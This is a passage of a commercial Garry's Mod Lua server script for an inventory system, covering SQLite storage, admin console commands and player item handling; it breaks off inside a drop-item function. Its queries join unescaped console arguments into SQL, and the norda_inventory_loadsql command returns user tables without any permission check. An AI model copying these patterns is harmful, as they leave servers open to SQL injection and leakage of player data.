/* 
- Product of osgmod.com -
Script create by Nordahl you can find here : https://osgmod.com/gmod-scripts/3939/gmod-advanced-inventory-system
Profile page of the Creator : https://osgmod.com/profiles/76561198033784269

Gmod Script Market Place : https://osgmod.com/gmod-scripts/page-1

- Do not duplicate or reproduce.
- By buying my scripts you contribute to the creations and the updates
- Dont leak, Lack of recognition fuelled by thanks does not bring food to the table
- Respect my work please

Code Minified with Originahl-Scripts Software : https://osgmod.com/en/help/code-minification-optimisation

The satisfied members who offered the coffee and supported me : https://osgmod.com/coffee
*/

local cfg=nordahl_cfg_3939

local lg=cfg.lang
local Ranks_Setting={}

local iswep
timer.Simple(0,function()iswep=list.Get("Weapon")end)

function cfg.eRight(a)
return a:IsSuperAdmin()or (a.CheckUserAccess and a:CheckUserAccess('inventory_system'))or cfg.printmsg(a,"You are not admin")
end
local function id64_slot(p)return p.ID64_slot or p:SteamID64()end

util.AddNetworkString('nor_inventory_1')
util.AddNetworkString('nor_inventory_2')
util.AddNetworkString('nor_inventory_hud')

function cfg.SQS(str)return string.Left(str,string.len(str)-1)end
function cfg.SQA(str)return string.Left(str,string.len(str)-5)end
function cfg.sqlCreateTable(tab,vars)sql.Query("CREATE TABLE IF NOT EXISTS "..tab.."("..vars..")")end
function cfg.sqlResetTable(tab)sql.Query("DELETE FROM "..tab)end
function cfg.sqlLoad(tab,w)local req="SELECT * FROM "..tab.." "..w..";"
local val=sql.Query(req)return val or {} end

cfg.stats=0
cfg.sqlTabs={
inventory_data={"norda_inventory_users","ORDER BY Last_Connection DESC"},
a_rank={"norda_inventory_ranks",""},
a_jobs={"norda_inventory_jobs",""},

pw_access={"norda_inventory_list",""},
a_mod_inventory={"a_mod_inventory",""},

s_staff={"norda_inventory_users","ORDER BY Last_Connection DESC"},
s_staff_n={"norda_inventory_users","ORDER BY Last_Connection DESC"},
}
cfg.wTabs={
pw_access={" WHERE Role=",''},
s_staff={" WHERE SteamID=",''},
s_staff_n={" WHERE Name LIKE ",'%'},
}

function cfg.norda_inventory_loadsql(a,b,c)
local tab=cfg.sqlTabs[c[1]]
local w=" "
if c[2] and c[2]!="xxx" then
local tab2=cfg.wTabs[c[1]]
w=tab2[1]..'"'..tab2[2]..c[2]..tab2[2]..'" '..tab[2]
end
if c[3] then
w=tab[2].." Limit "..((c[3]-1)*cfg.row_per_page)..","..cfg.row_per_page
end
local val=cfg.sqlLoad(tab[1],w)
if val then
net.Start('nor_inventory_2')
net.WriteString(c[1])
net.WriteTable(val)
net.Send(a)
end
end
concommand.Add("norda_inventory_loadsql",cfg.norda_inventory_loadsql)

function cfg.norda_inventory_system(a)a:ConCommand("nord_inv_info")end

cfg.rangs=cfg.rangs or {}
cfg.jobs=cfg.jobs or {}
cfg.hud=cfg.hud or {}

function cfg.norda_inventory_hud_share(a,share)
net.Start('nor_inventory_hud')
net.WriteTable(cfg.hud)
if !share then
net.Send(a)
else
net.Broadcast()
end
end

function cfg.norda_inventoryvar_load()
cfg.hud={}
local val=sql.Query("SELECT AccessID,Status FROM norda_inventory_setting;")
if val then
for k,v in pairs(val)do
cfg.hud[v.AccessID]=v.Status
cfg[v.AccessID]=v.Status
end
end

local setting=sql.Query("SELECT AccessID,Status FROM a_mod_inventory;")
if setting then
for k,v in pairs(setting)do
cfg.Modules[v.AccessID](v.Status+0)
end
end

local setting=sql.Query("SELECT Role,AccessID,Status FROM norda_inventory_list;")
if setting then
for k,v in pairs(setting)do
if !Ranks_Setting[v.Role] then
Ranks_Setting[v.Role]={}
end
Ranks_Setting[v.Role][v.AccessID]=v.Status+0
end
end
end

function cfg.sqlInsert(tab,vars)
local idx,var="",""
for k,v in pairs(vars)do
idx=idx.."\""..k.."\","

if isnumber(v)then
var=var..""..v..","
else
var=var.."\""..v.."\","
end
end
idx,var=cfg.SQS(idx),cfg.SQS(var)
local query="INSERT INTO "..tab.."("..idx..")VALUES("..var..")"
--print(query)
sql.Query(query)
end

function cfg.sqlRemove(ply,tab,vars,userid)
local var="",""
for k,v in pairs(vars)do
var=var..""..k.."="..v.." AND "
end
var=cfg.SQA(var)
local query="DELETE FROM "..tab.." WHERE "..var..";"
--print(query)
sql.Query(query)
end

function cfg.sqlUpdate(tab,vars)
local var1,var2="",""
for k,v in pairs(vars[1])do
var1=var1..""..k.."="..v..","
end
var1=cfg.SQS(var1)
local where=""
if vars[2] then
where="WHERE "
for k,v in pairs(vars[2])do
var2=var2..""..k.."="..v.." AND "
end
var2=cfg.SQA(var2)
where=where..var2
end

local request="UPDATE "..tab.." SET " ..var1.. " "..where..";"
sql.Query(request)
return request
end

local GetAmmos=game.GetAmmoName
local request_save={
save_inv=function(ply,c)
cfg.sqlUpdate("norda_inventory_users",{{inventory_slot='\''..c[2]..'\''},{SteamID='"'..c[1]..'"'}})
end,
save_wep=function(ply,c)
local inv_wep={}
for k,v in pairs(ply:GetWeapons())do
inv_wep[v:GetClass()]={v:Clip1(),v:Clip2()}
end
local swep=util.TableToJSON(inv_wep)
cfg.sqlUpdate("norda_inventory_users",{{inv_wep='\''..swep..'\''},{SteamID='"'..c[1]..'"'}})
end,
save_ammo=function(ply,c)
local inv_muni={}
for k,v in pairs(ply:GetAmmo())do
inv_muni[GetAmmos(k)]=v
end
local ammo=util.TableToJSON(inv_muni)
cfg.sqlUpdate("norda_inventory_users",{{inv_muni='\''..ammo..'\''},{SteamID='"'..c[1]..'"'}})
end,
save_all=function(ply,c)
if !ply.norda_game_spawned or ply.norda_game_spawned==3 then
local str=util.TableToJSON(ply.Norda_Inventory)
local last_wep=ply:GetActiveWeapon()
if IsValid(last_wep)then
last_wep=last_wep:GetClass()
else
last_wep=""
end

cfg.sqlUpdate("norda_inventory_users",{{inventory_slot='\''..str..'\''},{SteamID='"'..c[1]..'"'}})
cfg.sqlUpdate("norda_inventory_users",{{last_wep='\''..last_wep..'\''},{SteamID='"'..c[1]..'"'}})

if cfg.save_weps==1 then
local inv_wep={}
for k,v in pairs(ply:GetWeapons())do
inv_wep[v:GetClass()]={v:Clip1(),v:Clip2()}
end
local swep=util.TableToJSON(inv_wep)
cfg.sqlUpdate("norda_inventory_users",{{inv_wep='\''..swep..'\''},{SteamID='"'..c[1]..'"'}})
end

if cfg.save_ammos==1 then
local inv_muni={}
for k,v in pairs(ply:GetAmmo())do
inv_muni[GetAmmos(k)]=v
end
local ammo=util.TableToJSON(inv_muni)
cfg.sqlUpdate("norda_inventory_users",{{inv_muni='\''..ammo..'\''},{SteamID='"'..c[1]..'"'}})
end
end
end,

reset_inv=function(ply,c)cfg.sqlUpdate("norda_inventory_users",{{inventory_slot='\'[]\''},{SteamID='"'..c[1]..'"'}})end,
reset_ammo=function(ply,c)cfg.sqlUpdate("norda_inventory_users",{{inv_muni='\'[]\''},{SteamID='"'..c[1]..'"'}})end,
reset_wep=function(ply,c)cfg.sqlUpdate("norda_inventory_users",{{inv_wep='\'[]\'',last_wep='\'\''},{SteamID='"'..c[1]..'"'}})end,
reset_invmax=function(ply,c)
cfg.sqlUpdate("norda_inventory_users",{{inventorymax=cfg.begin_inv_slots},{SteamID='"'..c[1]..'"'}})
end,

add_invmax=function(ply,c)
local inventorymax=c[2]+0
if inventorymax>cfg.MaxInv_max then
inventorymax=cfg.MaxInv_max
end
cfg.sqlUpdate("norda_inventory_users",{{inventorymax=inventorymax},{SteamID='"'..c[1]..'"'}})
end,
}

cfg.Modules={
pure_backup=function(n)cfg.pure_backup=n end,
save_inventory=function(n)cfg.save_inventory=n end,
save_weps=function(n)cfg.save_weps=n end,
save_ammos=function(n)cfg.save_ammos=n end,
periodic_backup=function(n)cfg.periodic_backup=n
if n==0 then
timer.Remove("periodic_backup")
else
timer.Create("periodic_backup",n,0,function()
for k,v in ipairs(player.GetAll())do
if v:Alive()and v.Norda_Inventory and(!nordahl_cfg_3931 or(v.norda_game_spawned and v.norda_game_spawned==3))then
request_save["save_all"](v,{id64_slot(v)})
end
end
end)
end
end,
inventory_loot=function(n)cfg.inventory_loot=n end,
chance_loot=function(n)cfg.chance_loot=n end,
inv_afterdeath=function(n)cfg.inv_afterdeath=n end,
inv_maxreset=function(n)cfg.inv_maxreset=n end,
begin_inv_slots=function(n)cfg.begin_inv_slots=n end,
notification_stock=function(n)cfg.notification_stock=n end,
inv_strip_wep=function(n)cfg.inv_strip_wep=n end,
inv_strip_ammo=function(n)cfg.inv_strip_ammo=n end,
inv_give_hand=function(n)cfg.inv_give_hand=n end,
wep_afterdeath=function(n)cfg.wep_afterdeath=n end,
ammo_afterdeath=function(n)cfg.ammo_afterdeath=n end,
itm_phy=function(n)cfg.itm_phy=n end,
}

local tab_listcmd={
del_lr=function(ply,c)
cfg.sqlRemove(ply,"norda_inventory_ranks",{Role='"'..c[2]..'"'})
cfg.sqlRemove(ply,"norda_inventory_list",{Role='"'..c[2]..'"'})
Ranks_Setting[c[2]]=nil
end,
del_lj=function(ply,c)
cfg.sqlRemove(ply,"norda_inventory_jobs",{Role='"'..c[2]..'"'})
cfg.sqlRemove(ply,"norda_inventory_list",{Role='"'..c[2]..'"'})
Ranks_Setting[c[2]]=nil
end,
pw_access_u=function(ply,c)
local num=c[4]+0
cfg.sqlUpdate("norda_inventory_list",{{Status=num},{AccessID='"'..c[2]..'"',Role='"'..c[3]..'"'}})
if !Ranks_Setting[c[3]] then
Ranks_Setting[c[3]]={}
end
Ranks_Setting[c[3]][c[2]]=num
local var="ON"
if num==0 then
var="OFF"
end

local team_filter={[0]=1,[1001]=1}
for k,v in ipairs(player.GetAll())do
if !team_filter[v:Team()] then cfg.user_rld_mdl(v)
v:ConCommand("inventory_func 3 "..v.inventory_off)
end
end


cfg.printmsg(ply,c[3]..": "..lg[c[2]]..": "..var)
end,
a_mod_inventory=function(ply,c)
local num=c[3]+0
cfg.sqlUpdate("a_mod_inventory",{{Status=num},{AccessID='"'..c[2]..'"'}})
cfg.Modules[c[2]](num)
local var="ON"
if num==0 then
var="OFF"
end
cfg.printmsg(ply,lg[c[2]]..": "..var)
end,
reset_inventory=function(ply,c)
local user=player.GetBySteamID64(string.match(c[2],"([^_]+)"))
if IsValid(user) and id64_slot(user)==c[2] then
user.Norda_Inventory={}
cfg.Download_Inventory(user)
cfg.printmsg(user,"Your inventory has been reset by the admin")
end
request_save["save_inv"](nil,{c[2],'[]'})
end,
reset_weapons=function(ply,c)
local user=player.GetBySteamID64(string.match(c[2],"([^_]+)"))
if IsValid(user) and id64_slot(user)==c[2] then
user:StripWeapons()
cfg.printmsg(user,"Your weapons has been reset by the admin")
end
request_save["reset_wep"](nil,{c[2]})
end,
reset_ammos=function(ply,c)
local user=player.GetBySteamID64(string.match(c[2],"([^_]+)"))
if IsValid(user) and id64_slot(user)==c[2] then
user:StripAmmo()
cfg.printmsg(user,"Your ammunitions has been reset by the admin")
end
request_save["reset_ammo"](nil,{c[2]})
end,

add_invmax=function(ply,c)
local inventorymax=c[3]+0
local user=player.GetBySteamID64(string.match(c[2],"([^_]+)"))
if IsValid(user) and id64_slot(user)==c[2] then
user:setMaxInventory(inventorymax)
end
cfg.printmsg(ply,"Inventory edited by admin")
request_save["add_invmax"](ply,{c[2],inventorymax})
end,
del_a=function(ply,c)cfg.sqlRemove(ply,"norda_inventory_users",{SteamID='"'..c[2]..'"'},c[2])end,
r_style=function(ply,c)
cfg.Reset_Setting()
cfg.norda_inventoryvar_load()cfg.norda_inventory_hud_share(ply,true)cfg.printmsg(ply,"INVENTORY Settings RESETED")
end,
r_mod=function(ply,c)
cfg.Reset_Modules()
cfg.norda_inventoryvar_load()cfg.norda_inventory_hud_share(ply,true)cfg.printmsg(ply,"INVENTORY Module RESETED")
end,
r_jr=function(ply,c)
cfg.Reset_Jobsrank_Set()
cfg.norda_inventoryvar_load()cfg.norda_inventory_hud_share(ply,true)cfg.printmsg(ply,"INVENTORY Jobs and Ranks RESETED")
end,
r_uinv=function(ply,c)
cfg.sqlUpdate("norda_inventory_users",{{inventory_slot='\'[]\''}})
for k,v in ipairs(player.GetAll())do
v.Norda_Inventory={}
end
net.Start("Download_Inventory")
net.WriteTable({})
net.Broadcast()
cfg.printmsg(ply,"USERS INVENTORY RESETED")
end,
}

function cfg.norda_admin_inv_system(a,b,c)
if cfg.eRight(a)!=true then return end
local cid=c[1]
if cid then
tab_listcmd[cid](a,c)
end
end
concommand.Add("norda_admin_inv_system",cfg.norda_admin_inv_system)

function cfg.inventory_upgrade_spawn(a,b,c)
if cfg.eRight(a)!=true then return end
local class=c[1]
if !cfg.Inventory_Secure_List[class] then cfg.printmsg(ply,"Impossible to spawn: "..class)return end
local pos,hit,ang=cfg.itemposhit(a)
local cash=ents.Create(class)
cash:SetPos(pos)
cash:SetAngles(ang)
cash:Spawn()
end
concommand.Add("inventory_upgrade_spawn",cfg.inventory_upgrade_spawn)

function cfg.printmsg(p,txt)
p:PrintMessage(HUD_PRINTTALK,txt)
p:PrintMessage(HUD_PRINTCENTER,txt)
return false
end

function cfg.msgall(e,p2,txt)
local txt="Norda Inventory System v"..cfg.Ver.." : "..txt
if cfg.Console_notifications==1 then
MsgAll(txt)
end
if IsValid(e)then e:ChatPrint(txt)end
if p2!=e then
if IsValid(p2)then p2:ChatPrint(txt)end
end
end

cfg.tab_admin={
dsearch=function(e,p2,c)cfg.msgall(e,p2,p2:Nick().." Search : "..c[3])timer.Simple(0,function()cfg.norda_inventory_loadsql(p2,b,{c[4],c[3]})end)end,
inventory_data=function(e,p2,c)
cfg.tab_rqt.staff(e,p2,e:SteamID64(),e:Nick(),c[3],c[4],p2:Nick(),p2:SteamID64())end,
ms_staff=function(e,p2,c)
local e=player.GetBySteamID64(c[3])
cfg.tab_rqt.staff(e,p2,c[3],c[4],c[5],c[6],p2:Nick(),p2:SteamID64())
timer.Simple(0,function()cfg.norda_inventory_loadsql(p2,b,{"s_staff",nil,1})end)
end,
add_new_rank=function(e,p2,c)
if cfg.eRight(p2)!=true then return end
cfg.msgall(e,p2,p2:Nick().." Add a rank : "..c[4])
cfg.sqlInsert("norda_inventory_ranks",{Role=c[3],Role_Name=c[4]})
cfg.RJ_Cache_Setting(c[3])
timer.Simple(0,function()cfg.norda_inventory_loadsql(p2,b,{"a_rank"})end)
end,
add_new_job=function(e,p2,c)
if cfg.eRight(p2)!=true then return end
cfg.msgall(e,p2,p2:Nick().." Add a job : "..c[4])
cfg.sqlInsert("norda_inventory_jobs",{Role=c[3],Role_Name=c[4]})
cfg.RJ_Cache_Setting(c[3])
timer.Simple(0,function()cfg.norda_inventory_loadsql(p2,b,{"a_jobs"})end)
end,
}

local function FX(ply)cfg.norda_inventory_system(ply)return false end
concommand.Add("norda_inventory_system",FX)
concommand.Add("inventory_admin",FX)

if cfg.FX_to_Open=="F1" then
hook.Add("ShowHelp","norda_inv_manage_F1",FX)
elseif cfg.FX_to_Open=="F2" then
hook.Add("ShowTeam","norda_inv_manage_F2",FX)
elseif cfg.FX_to_Open=="F3" then
hook.Add("ShowSpare1","norda_inv_manage_F3",FX)
elseif cfg.FX_to_Open=="F4" then
hook.Add("ShowSpare2","norda_inv_manage_F4",FX)
end

local function mod_system_check0(a)
local tm,cat,job,group=a:Team(),"","",a:GetUserGroup()
if RPExtraTeams then
cat,job=string.lower(RPExtraTeams[tm].category),RPExtraTeams[tm].command
else
cat=team.GetName(tm)
job=cat
end
local tab=Ranks_Setting[cat] or Ranks_Setting[job] or Ranks_Setting[group] or {}
return tab
end

function cfg.user_rld_mdl(a)
local tab=mod_system_check0(a)
a.inventory_slot_max=tab["inventory_slot_max"]or 0
a.inventory_off=tab["inventory_off"] or 0
if a.inventory_slot_max>0 then hook.Run("MaxInventory_Update",a)end
end

local team_filter={[0]=1,[1001]=1}
hook.Add("PlayerChangedTeam","PlayerChangedTeam_3939",function(a,b,c)
if !c or a.norda_game_spawned and a.norda_game_spawned<3 then return end
timer.Simple(0,function()if !team_filter[c] then cfg.user_rld_mdl(a)end end)
end)

function cfg.nord_inv_plyinit(a)
timer.Simple(0.1,function()if IsValid(a)then
if !a.inventory_slot_max then cfg.user_rld_mdl(a)end
local id64,name=id64_slot(a),a:Nick()

local val=cfg.sqlLoad("norda_inventory_users"," WHERE SteamID=\""..id64.."\"")
local v=val[1]
local tab1,tab2,last_wep={},{},""

if v then
if cfg.inv_strip_ammo==1 then a:StripAmmo()end
if cfg.inv_strip_wep==1 then a:StripWeapons()end
a:setMaxInventory(v.inventorymax+0)
a.Norda_Inventory=util.JSONToTable(v.inventory_slot)
if cfg.save_weps==1 then tab1,last_wep=util.JSONToTable(v.inv_wep),v.last_wep end
if cfg.save_ammos==1 then tab2=util.JSONToTable(v.inv_muni)end
else
local ot=os.time()

cfg.sqlInsert('norda_inventory_users',{SteamID=id64,Name=name,inventory_slot='[]',inv_wep='[]',inv_muni='[]',last_wep='',inventorymax=cfg.begin_inv_slots,Last_Connection=ot})
a:setMaxInventory(cfg.begin_inv_slots)
a.Norda_Inventory={}
v={Last_Connection=ot}
end

a:SetSessionMax(v.Last_Connection)

a:ConCommand("inventory_func 3 "..a.inventory_off)
for k,v in pairs(a.Norda_Inventory)do
if v[2]<=0 and !iswep[v[1]] then
table.remove(a.Norda_Inventory,k)
end
end

cfg.Download_Inventory(a)
if cfg.inv_give_hand==1 then a:Give("norda_hand")end
for k,v in pairs(tab1)do
local wep=a:GetWeapon(k)
if !IsValid(wep) and weapons.Get(k) then
local wep2=a:Give(k,true)
--local wep2=a:GetWeapon(k)

if v[1]>0 then wep2:SetClip1(v[1])end
if v[2]>0 then wep2:SetClip2(v[2])end
end
end

for k,v in pairs(tab2)do a:GiveAmmo(v,k,true)end
if last_wep!="" then a:SelectWeapon(last_wep)end
cfg.user_rld_mdl(a)
end
end)
end

function cfg.Quote(arg)return '"'..arg..'"' end
function cfg.dbf(a,b)cfg.sqlUpdate('norda_inventory_setting',{{Status='"'..a..'"'},{AccessID='"'..b..'"'}})end

function cfg.Reset_Setting()
cfg.sqlResetTable("norda_inventory_setting")
cfg.sqlInsert('norda_inventory_setting',{AccessID='hud_x',Status=50})
cfg.sqlInsert('norda_inventory_setting',{AccessID='hud_y',Status=50})
cfg.sqlInsert('norda_inventory_setting',{AccessID='hud_w',Status=33})
cfg.sqlInsert('norda_inventory_setting',{AccessID='hud_h',Status=85})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_bg_clr',Status="0 0 0 0"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_blk_clr',Status="0 0 0 150"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_bg_info',Status="0 0 0 150"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_case_bg',Status="0 0 0 0"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_case_clr',Status=string.FromColor(Color(231,228,220,255))})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_case_rnd',Status=4})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_bt_clr',Status=string.FromColor(Color(0,162,232,255))})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_bt_txt',Status="255 255 255 255"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_title_clr',Status="255 255 255 255"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_txt_clr',Status="255 255 255 255"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_case_px',Status=62})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_activated',Status=1})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_character',Status=1})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_equipments',Status=1})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_stats',Status=1})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_blur',Status=0})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_icon',Status=0})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_percent',Status=0})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_bottom',Status=1})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_rarity_clr',Status=1})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_lock_s',Status=1})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_cam',Status=1})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_item_img',Status=0})

cfg.sqlInsert('norda_inventory_setting',{AccessID='Sound_Store_FX',Status="npc/zombie/foot_slide2.wav"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='Sound_Drop_FX',Status="npc/zombie/foot_slide2.wav"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='Sound_Open_FX',Status="npc/zombie/foot_slide2.wav"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='Sound_Close_FX',Status="npc/zombie/foot_slide2.wav"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='Sound_Button_FX',Status="npc/zombie/foot_slide2.wav"})
cfg.sqlInsert('norda_inventory_setting',{AccessID='inv_img_bkg',Status=""})
end

function cfg.Reset_Modules()
cfg.sqlResetTable("a_mod_inventory")
cfg.sqlInsert('a_mod_inventory',{AccessID='pure_backup',Status=0})
cfg.sqlInsert('a_mod_inventory',{AccessID='periodic_backup',Status=180})
cfg.sqlInsert('a_mod_inventory',{AccessID='save_inventory',Status=1})
cfg.sqlInsert('a_mod_inventory',{AccessID='save_weps',Status=1})
cfg.sqlInsert('a_mod_inventory',{AccessID='save_ammos',Status=1})
cfg.sqlInsert('a_mod_inventory',{AccessID='notification_stock',Status=1})
cfg.sqlInsert('a_mod_inventory',{AccessID='inventory_loot',Status=0})
cfg.sqlInsert('a_mod_inventory',{AccessID='chance_loot',Status=0})
cfg.sqlInsert('a_mod_inventory',{AccessID='inv_afterdeath',Status=0})
cfg.sqlInsert('a_mod_inventory',{AccessID='inv_maxreset',Status=0})
cfg.sqlInsert('a_mod_inventory',{AccessID='begin_inv_slots',Status=24})
cfg.sqlInsert('a_mod_inventory',{AccessID='inv_strip_wep',Status=0})
cfg.sqlInsert('a_mod_inventory',{AccessID='inv_strip_ammo',Status=1})
cfg.sqlInsert('a_mod_inventory',{AccessID='inv_give_hand',Status=1})
cfg.sqlInsert('a_mod_inventory',{AccessID='ammo_afterdeath',Status=0})
cfg.sqlInsert('a_mod_inventory',{AccessID='wep_afterdeath',Status=0})
cfg.sqlInsert('a_mod_inventory',{AccessID='itm_phy',Status=0})
end

function cfg.Reset_Jobsrank_Set()
cfg.tab_pow={'superadmin','admin','vip','mayor'}
cfg.sqlResetTable("norda_inventory_ranks")
cfg.sqlInsert('norda_inventory_ranks',{Role='superadmin',Role_Name='SuperAdmin'})
cfg.sqlInsert('norda_inventory_ranks',{Role='admin',Role_Name='Admin'})
cfg.sqlInsert('norda_inventory_ranks',{Role='moderator',Role_Name='Moderator'})
cfg.sqlInsert('norda_inventory_ranks',{Role='vip',Role_Name='VIP'})
cfg.sqlResetTable("norda_inventory_jobs")
cfg.sqlInsert('norda_inventory_jobs',{Role='mayor',Role_Name='Mayor'})
cfg.sqlResetTable("norda_inventory_list")
for k,v in ipairs(cfg.tab_pow)do
cfg.RJ_Cache_Setting(v)
end
end

local function Reset_Jobsrank_Set(a,b,c)
if cfg.eRight(a)!=true then return end
cfg.Reset_Jobsrank_Set()
end
concommand.Add("inventory_reset_jr_settings",cfg.Reset_Jobsrank_Set)

function cfg.RJ_Cache_Setting(r)
cfg.sqlInsert('norda_inventory_list',{AccessID='inventory_off',Role=r,Status=0})
cfg.sqlInsert('norda_inventory_list',{AccessID='inventory_slot_max',Role=r,Status=0})
end

function cfg.Initialize()
if sql.TableExists('norda_inventory_users')==false then
local ot=os.time()+0
cfg.sqlCreateTable('norda_inventory_users','SteamID TEXT NOT NULL PRIMARY KEY,Name,inventory_slot TEXT,inventorymax INT,inv_wep TEXT,inv_muni TEXT,last_wep TEXT,Last_Connection')
cfg.sqlCreateTable('norda_inventory_ranks','Role TEXT NOT NULL PRIMARY KEY,Role_Name')
cfg.sqlCreateTable('norda_inventory_jobs','Role TEXT NOT NULL PRIMARY KEY,Role_Name')
cfg.sqlCreateTable('norda_inventory_list','AccessID,Role,Status')
cfg.Reset_Jobsrank_Set()
cfg.sqlCreateTable('a_mod_inventory','AccessID,Status')
cfg.Reset_Modules()
cfg.sqlCreateTable('norda_inventory_setting','AccessID,Status')
cfg.Reset_Setting()
end
cfg.admin_system_launched=true
cfg.norda_inventoryvar_load()
end

function cfg.norda_inventory_save(a)
if cfg.save_inventory==1 then a:NInv_Save_All()end
end

util.AddNetworkString("Download_Inventory")
function cfg.Download_Inventory(ply)
net.Start("Download_Inventory")
net.WriteTable(ply.Norda_Inventory)
net.Send(ply)
end
concommand.Add("norda_dl_inv",cfg.Download_Inventory)

util.AddNetworkString("Inventory_Stock")
local function Inventory_Stock(ply,class,num,mdl)
net.Start("Inventory_Stock")
net.WriteString(class)
net.WriteString(num)
net.WriteString(cfg.notification_stock)
net.WriteString(mdl)
net.Send(ply)
end

util.AddNetworkString("Inventory_Remove")
local function Inventory_Remove(ply,id,qt)
net.Start("Inventory_Remove")
net.WriteString(id)
net.WriteString(qt)
net.Send(ply)
end

function cfg.norda_drop_itm(ply,b,c)
local id,qt=c[1]+0,c[2]+0
ply:DropItem(id,qt)
end
concommand.Add("norda_drop_itm",cfg.norda_drop_itm)

function cfg.norda_use_itm(ply,b,c)
local id,qtuse=c[1]+0,c[2]+0
local item=ply.Norda_Inventory[id]
local qt=item[2]
if qtuse>0 and qt>0 and qt>=qtuse then
local act=cfg.Items_Use_Functions[item[1]]
if act then
local icls=act[c[3]+0]
icls.func(ply)
if icls.consumable==0 then return end
end
ply:UseItem(id,qtuse)
end
end
concommand.Add("norda_use_itm",cfg.norda_use_itm)

function cfg.norda_equip_itm(ply,b,c)
local id=c[1]+0
local item=ply.Norda_Inventory[id]
local class,qt,clip2=item[1],item[2],item[4]
Inventory_Remove(ply,id,qt)
local wep=ply:Give(class,true)
if IsValid(wep)then
if qt>=0 then wep:SetClip1(qt)end
if clip2>=0 then wep:SetClip2(clip2)end
end
ply:ConCommand("use "..class)
table.remove(ply.Norda_Inventory,id)
if cfg.pure_backup==1 then ply:NInv_Save_All()end
end
concommand.Add("norda_equip_itm",cfg.norda_equip_itm)

function cfg.CanAddItem(ply,ent,entclass)
if !IsValid(ent)and !entclass then return false end
local class=entclass or ent:GetClass()
if cfg.Items_Blacklist[class] then cfg.printmsg(ply,"Items: Blacklisted")return false end
local whitelist=cfg.Items_Whitelist[class]
if !whitelist then cfg.printmsg(ply,"Items: "..class.." is not whitelisted")return false end
if ent then
local tr=ply:GetEyeTrace()
if tr.StartPos:Distance(tr.HitPos)>80 or string.find(class,"func_")or ent:IsRagdoll()or ent:IsNPC()then return false end
--local hit=tr.Entity
--local phys=hit:GetPhysicsObject()
-- if phys:IsValid()then
-- local mass=hit.RPOriginalMass or phys:GetMass()
-- if mass>100 then return false end
-- end
end

if #ply.Norda_Inventory>=ply:GetMaxInventory()then
local StackMax=whitelist.StackMax or 1
for k,v in pairs(ply.Norda_Inventory)do
if class==v[1] and v[2]<StackMax then return true end
end
return false end
return true
end

local meta=FindMetaTable("Player")

function meta:UseItem(id,qt)
local tab=self.Norda_Inventory
local item=tab[id]
tab[id][2]=item[2]-qt
Inventory_Remove(self,id,qt)
if item[2]<=0 then table.remove(self.Norda_Inventory,id)end
if cfg.pure_backup==1 then self:NSave_Inventory()end
end

if cfg.Variable_sharing==1 then
function meta:SetMaxInventory(val)local add=self.inventory_slot_max if add<1 then add=0 else val=val+add end self:SetNWInt("inventory_max",val)end
function meta:SetSessionMax(val)self:SetNWInt("SessionMax",val)end
else
function meta:SetMaxInventory(val)local add=self.inventory_slot_max if add<1 then add=0 else val=val+add end self.inventory_max=val self:ConCommand("inventory_func 1 "..val)end
function meta:SetSessionMax(val)self.nsessionMax=val self:ConCommand("inventory_func 2 "..val)end
end

function meta:storeItem(class,qt,mdl,clip2)
local qt_dyn=qt
local tab=self.Norda_Inventory
local whitelist=cfg.Items_Whitelist[class]
if !iswep[class] and !whitelist then return end
if !iswep[class] then
local StackMax=whitelist.StackMax or 1
if whitelist and StackMax>0 then
for k,v in pairs(tab)do
if v[1]==class and whitelist and qt_dyn>0 then
if v[2]+qt_dyn<=StackMax then
tab[k][2]=tab[k][2]+qt_dyn
qt_dyn=0
elseif v[2]+qt_dyn>StackMax then
local moins=StackMax-v[2]
tab[k][2]=tab[k][2]+moins
qt_dyn=qt_dyn-moins
end
end
end
end
if qt_dyn>0 then table.insert(tab,{class,qt_dyn,mdl or "",clip2})end
else
if qt_dyn==-1 then qt_dyn=1 qt=1 end
table.insert(tab,{class,qt_dyn,mdl or "",clip2})
end
Inventory_Stock(self,class,qt,mdl or "")
self:EmitSound(cfg.Sound_Store_FX,40)
if cfg.pure_backup==1 then self:NInv_Save_All()end
end

function meta:CanAddItem(ent,class)return cfg.CanAddItem(self,ent,class)end

function meta:addItem(ent,quantity)
if !cfg.CanAddItem(self,ent)then return end
if ent and !ent.USED then
local class,mdl,qt=ent:GetClass(),ent:GetModel(),ent.qt or quantity or 1
ent.USED=true
ent:Remove()
self:storeItem(class,qt,mdl,0)
self:EmitSound(ent.Sound or "npc/zombie/foot_slide2.wav")
end
end

function cfg.norda_inv_unequipe(ply,b,c)
local class,id=c[1],c[2]+0
local wep=Entity(id)
if IsValid(wep)then
ply:storeItem(class,wep:Clip1(),wep:GetModel(),wep:Clip2())
ply:StripWeapon(class)
end
end
concommand.Add("norda_inv_unequipe",cfg.norda_inv_unequipe)

function meta:DropItem(id,qt)
local tab=self.Norda_Inventory
local item=tab[id]
if !item or id<=0 then return end
local itm_qt=item[2]
if iswep[item[1]] then
qt=itm_qt
elseif qt==0 or qt>itm_qt then
return
end

tab[id][2]=itm_qt-qt
